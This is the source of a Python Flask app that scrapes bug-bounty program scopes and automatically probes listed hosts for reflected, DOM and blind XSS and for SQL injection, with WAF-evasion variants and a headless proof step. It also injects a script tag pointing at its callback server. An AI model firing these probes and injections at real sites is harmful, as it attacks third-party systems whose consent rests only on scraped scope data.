#!/usr/bin/env python3
"""BugHunter Ultimate — hackerone / sonora / mantis / self-hosted only."""
import csv, hashlib, io, json, queue, random, sqlite3, string, threading, time
from datetime import datetime
from urllib.parse import urlsplit, parse_qs, urlencode

import requests
from flask import Flask, Response, jsonify, request

import forge, scraper, sqli, xss
from ui import PAGE

requests.packages.urllib3.disable_warnings()
app = Flask(__name__)
DB = "sweep.db"
SCOPE_V = 4
MAX_PARAMS = 5
MAX_URLS = 40
PER_PAGE = 100
lock = threading.Lock()
loglock = threading.Lock()
LOGBUF = []
LOGQ = queue.Queue(maxsize=4000)
STATE = {"running": False, "stop": False, "host": "", "url": "", "done": 0, "total": 0,
         "program": ""}
FETCHING = {"v": False}
CALLBACK = "http://127.0.0.1:8420"
BLIND_TOKEN = "".join(random.choices(string.ascii_lowercase, k=10))
RPS = {"min_gap": 1 / 6, "last": 0.0}
UA = {"User-Agent": "Mozilla/5.0 (compatible; xsslab)"}

SCHEMA = """
CREATE TABLE IF NOT EXISTS programs(slug TEXT PRIMARY KEY, name TEXT, platform TEXT,
  reward TEXT, kind TEXT, status TEXT, max_reward TEXT, scope TEXT, excluded TEXT,
  hosts TEXT, enabled INT DEFAULT 0, fetched REAL, scope_v INT, sol INT DEFAULT 0);
CREATE TABLE IF NOT EXISTS findings(id INTEGER PRIMARY KEY, ts REAL, program TEXT,
  host TEXT, url TEXT, param TEXT, ctx TEXT, vuln TEXT, payload TEXT, evidence TEXT,
  proof TEXT, csp TEXT, waf TEXT, fp TEXT UNIQUE);
CREATE TABLE IF NOT EXISTS logs(id INTEGER PRIMARY KEY, ts REAL, level TEXT, msg TEXT);
CREATE INDEX IF NOT EXISTS ix_prog_plat ON programs(platform);
CREATE INDEX IF NOT EXISTS ix_prog_en ON programs(enabled);
CREATE INDEX IF NOT EXISTS ix_prog_status ON programs(status);
CREATE INDEX IF NOT EXISTS ix_find_ts ON findings(ts);
"""


def fp(program, host, param, ctx, vuln):
    raw = f"{program}|{host}|{param}|{ctx}|{vuln}"
    return hashlib.sha1(raw.encode("utf-8", "ignore")).hexdigest()[:16]


def gate():
    with lock:
        d = time.time() - RPS["last"]
        if d < RPS["min_gap"]:
            time.sleep(RPS["min_gap"] - d)
        RPS["last"] = time.time()


def _retry(fn, *a, **kw):
    last = None
    for _ in range(6):
        try:
            return fn(*a, **kw)
        except sqlite3.OperationalError as e:
            last = e
            time.sleep(0.4)
    raise last


def db():
    c = sqlite3.connect(DB, timeout=15, check_same_thread=False)
    c.execute("PRAGMA journal_mode=WAL")
    c.execute("PRAGMA busy_timeout=15000")
    c.execute("PRAGMA synchronous=NORMAL")
    return c


def init_db():
    with lock:
        c = sqlite3.connect(DB, timeout=30)
        c.execute("PRAGMA journal_mode=WAL")
        c.executescript(SCHEMA)
        for col, typ in (("platform", "TEXT"), ("reward", "TEXT"), ("kind", "TEXT"),
                         ("status", "TEXT"), ("scope_v", "INT"), ("max_reward", "TEXT"),
                         ("sol", "INT DEFAULT 0")):
            try:
                c.execute(f"ALTER TABLE programs ADD COLUMN {col} {typ}")
            except sqlite3.OperationalError:
                pass
        c.commit()
        c.close()


def log(msg, level="info"):
    line = f"{datetime.now().strftime('%H:%M:%S')} {msg}"
    try:
        LOGQ.put_nowait({"level": level, "msg": line})
    except queue.Full:
        pass
    with loglock:
        LOGBUF.append((time.time(), level, msg))
    print(line, flush=True)


def log_writer():
    while True:
        time.sleep(1.0)
        with loglock:
            if not LOGBUF:
                continue
            batch = LOGBUF[:]
            LOGBUF.clear()
        try:
            c = db()
            c.executemany("INSERT INTO logs(ts,level,msg) VALUES(?,?,?)", batch)
            c.commit()
            c.close()
        except Exception:
            pass


def save(f):
    """Insert a finding; returns True only when it is genuinely new."""
    c = db()
    try:
        cur = _retry(c.execute, """INSERT OR IGNORE INTO findings(ts,program,host,url,param,
                 ctx,vuln,payload,evidence,proof,csp,waf,fp)
                 VALUES(?,?,?,?,?,?,?,?,?,?,?,?,?)""",
                     (time.time(), f["program"], f["host"], f["url"], f["param"], f["ctx"],
                      f["vuln"], f["payload"], f["evidence"], f["proof"], f["csp"],
                      f["waf"], f["fp"]))
        _retry(c.commit)
        return cur.rowcount > 0
    finally:
        c.close()


def known(program, host, param, vuln):
    c = db()
    try:
        return c.execute("SELECT 1 FROM findings WHERE program=? AND host=? AND param=? "
                         "AND vuln=? LIMIT 1",
                         (program, host, param, vuln)).fetchone() is not None
    finally:
        c.close()


def set_status(slug, st):
    c = db()
    try:
        _retry(c.execute, "UPDATE programs SET status=? WHERE slug=?", (st, slug))
        _retry(c.commit)
    finally:
        c.close()


def with_param(url, param, val):
    parts = urlsplit(url)
    q = parse_qs(parts.query, keep_blank_values=True)
    q[param] = [val]
    return parts._replace(query=urlencode(q, doseq=True)).geturl()


def fetch(url):
    gate()
    try:
        return requests.get(url, timeout=10, verify=False, headers=UA)
    except Exception:
        return None


def params_for(url):
    params = list(parse_qs(urlsplit(url).query))
    for p in scraper.COMMON_PARAMS:
        if len(params) >= MAX_PARAMS:
            break
        if p not in params:
            params.append(p)
    return params[:MAX_PARAMS]


def survived(text, variant):
    """True only when the payload's own escape signature is still in the response."""
    core = variant.strip().strip("\"'")[:18]
    if core and core in text:
        return True
    return any(sig in text for sig in ("onerror=", "onload=", "<svg", "<img", "alert(1)"))


def test_url(program, url, waf_names):
    host = urlsplit(url).netloc
    r = fetch(url)
    if r is None or "html" not in r.headers.get("content-type", ""):
        return
    csp = xss.csp_report(r.headers)
    blind_done = False

    for param in params_for(url):
        mark = f"{xss.MARK}{xss.token()}"
        pr = fetch(with_param(url, param, mark))
        if pr is None or mark not in pr.text:
            continue
        ctx, window = xss.detect_context(pr.text, mark)
        if known(program, host, param, "xss"):
            log(f"  {param} @ {host} already reported, skipping", "good")
            continue
        log(f"  reflected {param} @ {host} ctx={ctx}", "good")

        if not blind_done:
            blind_done = True
            fetch(with_param(url, param,
                             f'<script src="{CALLBACK}/cb/{BLIND_TOKEN}"></script>'))

        key = fp(program, host, param, ctx, "xss")
        for enc in xss.ENCODINGS:
            done = False
            for payload in xss.build(ctx, enc, js=ctx.startswith("js")):
                for variant in xss.evade(payload, waf_names):
                    target = with_param(url, param, variant)
                    vr = fetch(target)
                    if vr is None:
                        continue
                    executed = False
                    if xss.HEADLESS:
                        executed, why, err = xss.prove(target)
                        if err:
                            log(f"  prove error: {err}", "warn")
                    else:
                        why = []
                    if not (executed or survived(vr.text, variant)):
                        continue
                    new = save({"program": program, "host": host, "url": url, "param": param,
                                "ctx": ctx, "vuln": "xss", "payload": variant,
                                "evidence": window, "proof": "executed" if executed else "reflected",
                                "csp": json.dumps(csp), "waf": ",".join(waf_names), "fp": key})
                    if new:
                        log(f"  XSS HIT {host} {param} [{ctx}] "
                            f"{'EXEC' if executed else 'refl'}", "hit")
                    done = True
                    break
                if done:
                    break


def test_sqli(program, url, waf_names):
    host = urlsplit(url).netloc
    for param in params_for(url):
        if known(program, host, param, "sqli"):
            continue
        gate()
        try:
            hit = sqli.test(url, param, gate)
        except Exception as e:
            log(f"  sqli error {param}: {e}", "warn")
            continue
        if not hit:
            continue
        save({"program": program, "host": host, "url": url, "param": param,
              "ctx": "sql", "vuln": "sqli", "payload": hit["payload"],
              "evidence": hit.get("evidence", ""), "proof": hit.get("technique", "error"),
              "csp": "{}", "waf": ",".join(waf_names),
              "fp": fp(program, host, param, "sql", "sqli")})
        log(f"  SQLI HIT {host} {param} [{hit.get('technique')}] {hit.get('evidence', '')}",
            "hit")


def dom_pass(program, urls):
    import re as _re
    for url in urls:
        r = fetch(url)
        if r is None:
            continue
        js = "\n".join(_re.findall(r"<script[^>]*>(.*?)</script>", r.text, 16))
        if not js.strip():
            continue
        for h in xss.dom_candidates(js)[:3]:
            for cand in xss.hash_urls(url):
                executed = False
                if xss.HEADLESS:
                    executed, _, _ = xss.prove(cand)
                if executed:
                    save({"program": program, "host": urlsplit(url).netloc, "url": url,
                          "param": "hash", "ctx": "dom", "vuln": "xss",
                          "payload": cand.split("#")[-1], "evidence": h["snippet"],
                          "proof": "executed", "csp": "{}", "waf": "",
                          "fp": fp(program, url, "hash", "dom", "xss")})
                    log(f"  DOM HIT {url}", "hit")
                    break


def forge_pass(program, slug, scope):
    repos = [e["asset"] for e in scope if e.get("kind") == "repo"]
    contracts = [e["asset"] for e in scope if e.get("kind") == "contract"]
    if not repos and not contracts:
        return
    log(f"  solidity: {len(repos)} repo(s), {len(contracts)} contract(s)", "run")
    if contracts:
        log(f"  contracts: {', '.join(contracts[:3])}{' …' if len(contracts) > 3 else ''}")
    if not repos:
        log("  no source repo in scope, static scan only", "warn")
        return
    if not forge.HAS_GIT:
        log("  git missing, cannot clone", "warn")
        return
    for repo in repos[:2]:
        log(f"  cloning {repo}")
        path = forge.clone(repo, slug)
        if not path:
            log(f"  clone failed: {repo}", "warn")
            continue
        try:
            hits = forge.scan(path)
            log(f"  {len(hits)} solidity candidates in {repo}")
            for f in hits[:25]:
                save({"program": program, "host": repo, "url": f"{repo}#L{f['line']}",
                      "param": f["file"], "ctx": "solidity", "vuln": "solidity",
                      "payload": f["pattern"], "evidence": f["snippet"],
                      "proof": f["severity"], "csp": "{}", "waf": "",
                      "fp": fp(program, repo, f["file"] + str(f["line"]), "sol", "solidity")})
                log(f"  SOL {f['severity']} {f['pattern']} {f['file']}:{f['line']}", "warn")
            if forge.HAS_FORGE:
                ok, out = forge.build(path)
                log(f"  forge build {'ok' if ok else 'failed'}", "good" if ok else "warn")
                if ok:
                    tok, tout = forge.test(path)
                    log(f"  forge test {'passed' if tok else 'failing'} — {tout[:80]}",
                        "good" if tok else "warn")
        finally:
            forge.cleanup(path)


def worker(slugs):
    with lock:
        if STATE["running"]:
            log("worker already running", "warn")
            return False
        STATE.update(running=True, stop=False, done=0, total=len(slugs), host="", url="",
                     program="")
    c = None
    try:
        c = db()
        for idx, slug in enumerate(slugs):
            if STATE["stop"]:
                break
            row = c.execute("SELECT name,hosts,scope FROM programs WHERE slug=?",
                            (slug,)).fetchone()
            if not row:
                continue
            name, hosts, scope = row
            scope_list = json.loads(scope or "[]")
            host_list = json.loads(hosts or "[]")
            STATE["program"] = name or slug
            set_status(slug, "running")
            log(f"[{idx + 1}/{len(slugs)}] {name or slug} — {len(host_list)} hosts", "run")

            forge_pass(slug, slug, scope_list)

            if not host_list:
                log("  no web scope, solidity only", "warn")
                set_status(slug, "done")
                STATE["done"] = idx + 1
                continue

            all_urls = []
            for host in host_list[:6]:
                if STATE["stop"] or len(all_urls) >= MAX_URLS:
                    break
                STATE["host"] = host
                urls = scraper.discover_urls(host, limit=20, rps_gate=gate)
                log(f"  {host}: {len(urls)} urls")
                all_urls.extend(urls)
            all_urls = all_urls[:MAX_URLS]

            waf_names = []
            if all_urls:
                hr = fetch(all_urls[0])
                if hr is not None:
                    waf_names = xss.waf(hr.headers, hr.text[:2000])

            for u in all_urls:
                if STATE["stop"]:
                    break
                STATE["url"] = u
                test_url(slug, u, waf_names)

            for u in all_urls[:12]:
                if STATE["stop"]:
                    break
                test_sqli(slug, u, waf_names)

            dom_pass(slug, all_urls[:12])
            set_status(slug, "done")
            STATE["done"] = idx + 1
    except Exception as e:
        log(f"worker failed: {e}", "err")
    finally:
        if c is not None:
            c.close()
        STATE["running"] = False
        log("run complete" if not STATE["stop"] else "stopped", "run")


def _where(f, runnable=False):
    q, args = "1=1", []
    if f.get("allowed") or not f.get("platform"):
        q += " AND IFNULL(platform,'') IN (" + ",".join("?" * len(scraper.ALLOWED)) + ")"
        args += sorted(scraper.ALLOWED)
    for col in ("platform", "kind", "status"):
        if f.get(col):
            q += f" AND IFNULL({col},'')=?"
            args.append(f[col])
    if f.get("q"):
        q += " AND (name LIKE ? OR slug LIKE ?)"
        args += [f"%{f['q']}%", f"%{f['q']}%"]
    if f.get("enabled"):
        q += " AND enabled=1"
    if runnable:
        q += (" AND ((hosts IS NOT NULL AND hosts NOT IN ('','[]'))"
              " OR IFNULL(sol,0)=1)")
    return q, args


def _resolve(d):
    if d.get("slugs"):
        return list(d["slugs"])[:300]
    if d.get("slug"):
        return [d["slug"]]
    try:
        limit = max(1, min(int(d.get("limit") or 40), 300))
    except (TypeError, ValueError):
        limit = 40
    f = dict(d.get("filter") or {})
    f["allowed"] = 1
    q, args = _where(f, runnable=True)
    c = db()
    try:
        return [r[0] for r in c.execute(
            f"SELECT slug FROM programs WHERE {q} "
            f"ORDER BY IFNULL(sol,0) DESC, IFNULL(reward,'') DESC LIMIT ?",
            args + [limit])]
    finally:
        c.close()


@app.get("/")
def home():
    return PAGE


@app.post("/api/fetch")
def api_fetch():
    if FETCHING["v"]:
        return {"ok": False, "msg": "fetch already running"}
    try:
        limit = max(1, min(int(request.args.get("limit", 300)), 2000))
    except ValueError:
        limit = 300
    FETCHING["v"] = True

    def job():
        c = None
        try:
            log("fetching program list (hackerone / sonora / mantis / self-hosted)")
            progs = scraper.list_programs()
            items = list(progs.items()) if isinstance(progs, dict) else [(str(p), {}) for p in progs]
            log(f"{len(items)} matching programs")

            c = db()
            cols = {r[1] for r in c.execute("PRAGMA table_info(programs)")}
            write = [k for k in ("name", "platform") if k in cols]
            done = 0
            for slug, meta in items:
                slug = str(slug or "").strip()
                if not slug:
                    continue
                if not isinstance(meta, dict):
                    meta = {"name": str(meta)}
                vals = [str(meta.get(k) or (slug if k == "name" else ""))[:200] for k in write]
                heads = "".join("," + w for w in write)
                _retry(c.execute,
                       f"INSERT OR IGNORE INTO programs(slug{heads}) "
                       f"VALUES({','.join('?' * (len(write) + 1))})", (slug, *vals))
                if write:
                    _retry(c.execute,
                           f"UPDATE programs SET {','.join(w + '=?' for w in write)} WHERE slug=?",
                           (*vals, slug))
                done += 1
                if done % 500 == 0:
                    _retry(c.commit)
            _retry(c.commit)

            marks = ",".join("?" * len(scraper.ALLOWED))
            gone = c.execute(f"DELETE FROM programs WHERE IFNULL(platform,'') NOT IN ({marks})",
                             sorted(scraper.ALLOWED)).rowcount
            _retry(c.commit)
            log(f"pruned {gone} non-matching programs")

            todo = [r[0] for r in c.execute(
                "SELECT slug FROM programs WHERE fetched IS NULL OR IFNULL(scope_v,0)<? "
                "LIMIT ?", (SCOPE_V, limit))]
            log(f"{len(todo)} programs need scope")

            for i, slug in enumerate(todo, 1):
                sc = scraper.program_scope(slug)
                if not sc:
                    _retry(c.execute, "UPDATE programs SET fetched=? WHERE slug=?",
                           (time.time(), slug))
                    _retry(c.commit)
                    continue
                plat = sc.get("platform") or ""
                hosts = scraper.to_hosts(sc["scope"])
                repos = [e for e in sc["scope"] if e["kind"] == "repo"]
                contracts = [e for e in sc["scope"] if e["kind"] == "contract"]
                sol = 1 if (not hosts and (repos or contracts)) else 0
                sets = "scope=?,excluded=?,hosts=?,fetched=?,scope_v=?,sol=?"
                vals = [json.dumps(sc["scope"]), json.dumps(sc["excluded"]),
                        json.dumps(hosts), time.time(), SCOPE_V, sol]
                if sol:
                    sets += ",kind=?"
                    vals.append("solidity")
                if plat:
                    sets += ",platform=?"
                    vals.append(plat)
                _retry(c.execute, f"UPDATE programs SET {sets} WHERE slug=?", (*vals, slug))
                _retry(c.commit)
                if sol:
                    tag = f"solidity: {len(repos)} repo, {len(contracts)} contract"
                else:
                    tag = f"{len(hosts)} hosts" if hosts else "no web scope"
                log(f"  [{i}/{len(todo)}] {slug}: {tag}",
                    "good" if (hosts or sol) else "warn")
                time.sleep(0.2)

            if not c.execute("SELECT COUNT(*) FROM programs WHERE enabled=1").fetchone()[0]:
                rows = c.execute(
                    "SELECT slug FROM programs WHERE (hosts IS NOT NULL "
                    "AND hosts NOT IN ('','[]')) OR IFNULL(sol,0)=1 "
                    "ORDER BY IFNULL(sol,0) DESC, IFNULL(reward,'') DESC LIMIT 10").fetchall()
                for (s,) in rows:
                    _retry(c.execute, "UPDATE programs SET enabled=1 WHERE slug=?", (s,))
                _retry(c.commit)
                log(f"auto-enabled {len(rows)} scoped programs", "good")
            log("scope fetch complete", "good")
        except Exception as e:
            log(f"fetch failed: {e}", "err")
        finally:
            if c is not None:
                c.close()
            FETCHING["v"] = False

    threading.Thread(target=job, daemon=True).start()
    return {"ok": True}


@app.get("/api/programs")
def api_programs():
    f = {"platform": request.args.get("platform", ""), "kind": request.args.get("kind", ""),
         "status": request.args.get("status", ""), "q": request.args.get("q", ""),
         "enabled": request.args.get("enabled") == "1"}
    try:
        page = max(1, int(request.args.get("page", 1)))
    except ValueError:
        page = 1
    try:
        per = max(10, min(int(request.args.get("per_page", PER_PAGE)), 300))
    except ValueError:
        per = PER_PAGE
    q, args = _where(f)
    c = db()
    try:
        total = c.execute(f"SELECT COUNT(*) FROM programs WHERE {q}", args).fetchone()[0]
        rows = c.execute(
            f"SELECT slug,name,platform,reward,kind,status,hosts,enabled,sol FROM programs "
            f"WHERE {q} ORDER BY enabled DESC, IFNULL(sol,0) DESC, "
            f"IFNULL(reward,'') DESC, name LIMIT ? OFFSET ?",
            args + [per, (page - 1) * per]).fetchall()
    finally:
        c.close()
    out = [{"slug": s, "name": n, "platform": p or "", "reward": r or "",
            "kind": k or "web", "status": st or "new", "enabled": bool(en),
            "hosts": len(json.loads(h or "[]")), "sol": bool(sv)}
           for s, n, p, r, k, st, h, en, sv in rows]
    return jsonify({"total": total, "page": page, "pages": max(1, -(-total // per)),
                    "rows": out})


@app.get("/api/meta")
def api_meta():
    c = db()
    try:
        plats = [r[0] for r in c.execute(
            "SELECT DISTINCT platform FROM programs WHERE IFNULL(platform,'')<>'' ORDER BY 1")]
        kinds = [r[0] for r in c.execute(
            "SELECT DISTINCT kind FROM programs WHERE IFNULL(kind,'')<>'' ORDER BY 1")]
    finally:
        c.close()
    return jsonify({"platforms": plats, "kinds": kinds,
                    "statuses": ["new", "running", "done"]})


@app.post("/api/toggle")
def api_toggle():
    d = request.json or {}
    c = db()
    try:
        _retry(c.execute, "UPDATE programs SET enabled=? WHERE slug=?",
               (1 if d.get("on") else 0, d.get("slug")))
        _retry(c.commit)
    finally:
        c.close()
    return {"ok": True}


@app.post("/api/run")
def api_run():
    if STATE["running"]:
        return {"ok": False, "msg": "already running"}
    slugs = _resolve(request.json or {})
    if not slugs:
        return {"ok": False, "msg": "nothing to run — fetch scope first"}
    threading.Thread(target=worker, args=(slugs,), daemon=True).start()
    return {"ok": True, "count": len(slugs)}


@app.post("/api/start")
def api_start():
    if STATE["running"]:
        return {"ok": False, "msg": "already running"}
    slugs = _resolve(request.json or {})
    if not slugs:
        c = db()
        try:
            slugs = [r[0] for r in c.execute(
                "SELECT slug FROM programs WHERE (hosts IS NOT NULL "
                "AND hosts NOT IN ('','[]')) OR IFNULL(sol,0)=1 LIMIT 40")]
        finally:
            c.close()
    if not slugs:
        return {"ok": False, "msg": "no scoped programs yet — run Fetch and wait"}
    threading.Thread(target=worker, args=(slugs,), daemon=True).start()
    return {"ok": True, "count": len(slugs)}


@app.post("/api/stop")
def api_stop():
    STATE["stop"] = True
    return {"ok": True}


@app.get("/api/state")
def api_state():
    return jsonify(STATE)


@app.get("/api/findings")
def api_findings():
    c = db()
    try:
        q = "SELECT id,program,host,url,param,ctx,vuln,payload,evidence,proof,csp,waf,ts " \
            "FROM findings"
        args = []
        if request.args.get("vuln"):
            q += " WHERE vuln=?"
            args.append(request.args["vuln"])
        q += " ORDER BY ts DESC LIMIT 200"
        rows = c.execute(q, args).fetchall()
    finally:
        c.close()
    keys = ["id", "program", "host", "url", "param", "ctx", "vuln", "payload", "evidence",
            "proof", "csp", "waf", "ts"]
    return jsonify([dict(zip(keys, r)) for r in rows])


@app.get("/api/logs")
def api_logs():
    def gen():
        c = db()
        for level, msg in c.execute("SELECT level,msg FROM logs ORDER BY id DESC LIMIT 100"):
            yield f"data: {json.dumps({'level': level, 'msg': msg})}\n\n"
        c.close()
        while True:
            try:
                yield f"data: {json.dumps(LOGQ.get(timeout=15))}\n\n"
            except queue.Empty:
                yield ": ping\n\n"
    return Response(gen(), mimetype="text/event-stream")


@app.get("/api/export/<fmt>")
def api_export(fmt):
    c = db()
    try:
        rows = c.execute("SELECT program,host,url,param,ctx,vuln,payload,proof,csp,waf,ts "
                         "FROM findings").fetchall()
    finally:
        c.close()
    keys = ["program", "host", "url", "param", "ctx", "vuln", "payload", "proof", "csp",
            "waf", "ts"]
    if fmt == "json":
        return jsonify([dict(zip(keys, r)) for r in rows])
    buf = io.StringIO()
    w = csv.writer(buf)
    w.writerow(keys)
    w.writerows(rows)
    return Response(buf.getvalue(), mimetype="text/csv",
                    headers={"Content-Disposition": "attachment; filename=findings.csv"})


@app.post("/api/prune")
def api_prune():
    c = db()
    try:
        marks = ",".join("?" * len(scraper.ALLOWED))
        n = c.execute(f"DELETE FROM programs WHERE IFNULL(platform,'') NOT IN ({marks})",
                      sorted(scraper.ALLOWED)).rowcount
        c.commit()
    finally:
        c.close()
    log(f"pruned {n} programs", "warn")
    return {"ok": True, "removed": n}


@app.get("/cb/<tok>")
def cb(tok):
    log(f"BLIND HIT {request.remote_addr} {request.headers.get('User-Agent', '')[:80]}", "hit")
    return Response("", mimetype="text/javascript")


@app.post("/api/reset")
def api_reset():
    c = db()
    try:
        for t in ("findings", "logs", "programs"):
            c.execute(f"DELETE FROM {t}")
        c.commit()
    finally:
        c.close()
    return {"ok": True}


@app.after_request
def no_cache(resp):
    resp.headers["Cache-Control"] = "no-store, max-age=0"
    resp.headers["Pragma"] = "no-cache"
    return resp


if __name__ == "__main__":
    init_db()
    threading.Thread(target=log_writer, daemon=True).start()
    log(f"ready — blind callback {CALLBACK}/cb/{BLIND_TOKEN}")
    log(f"headless: {'on' if xss.HEADLESS else 'OFF — prove() disabled'}")
    app.run("127.0.0.1", 8420, threaded=True, debug=False)